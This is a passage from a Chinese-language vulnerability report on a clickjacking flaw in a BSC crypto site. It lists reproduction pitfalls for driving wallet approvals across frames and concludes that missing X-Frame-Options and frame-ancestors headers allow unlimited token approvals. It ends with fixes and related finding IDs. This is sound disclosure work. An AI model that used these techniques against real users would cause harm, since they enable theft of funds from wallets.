3. **坐标算错**：父页有滚动/缩放/边框时必须用 `iframe.getBoundingClientRect()` 的 x,y 加子帧元素中心；父页覆盖层若未设 `pointer-events:none` 会吃掉点击。
4. **mock 的 `allowance` 恒为 MAX**：应用会跳过授权分支，看不到 approve。
5. **登录门未越过**：登录端点回包需与前端期望的 JSON 信封一致（`success/code/msg/data`），否则点「登录」无后续；本 harness 用 route.fulfill 合成。
6. **钱包不在 BSC(chainId 0x38)**：页面会先发 wallet_switchEthereumChain，mock 里要回 null 放行。
7. **代理**：走本地 HTTP 代理可能拿到代理页或 TLS 重置造成假阴性；实验室内网可 `--no-proxy-server` / `--noproxy '*'`。

## 结论与定级
- 站点确实缺 `X-Frame-Options` 与 `CSP frame-ancestors`，任意 origin 可嵌入。
- 真实可信点击能跨帧驱动受害者钱包完成**无限额 approve（ENG + USDT）**与**buy50 购卡支出（300e18）**，参数与站点线上合约配置一致。
- 最后一道门槛是钱包确认弹窗（本复现用 mock 自动确认，未接真钱包/真链），故定为 high：资金支出原语成立，利用需一次社会工程点击。
- 资金去向是站点自身配置的合约（非验证者可控地址）；登录签名在跨源子帧内产生，父页读不到（不构成 ATO）。

## 修复
根域与所有路由统一返回 `Content-Security-Policy: frame-ancestors 'self'`（或 `X-Frame-Options: SAMEORIGIN`）；授权金额改为最小必要额度而非 2^256-1。

## 关联
- 同目标另一条（不同漏洞）：bundle 硬编码 AES-128 通道密钥（KB id 661 / task#212 finding#152）。
- 本条为 finding#656，建议并入/升级既有 #26965（原 medium），并更正 #28515 的"6 次点击"为"8 次鼠标点击（6 个必需动作）"。
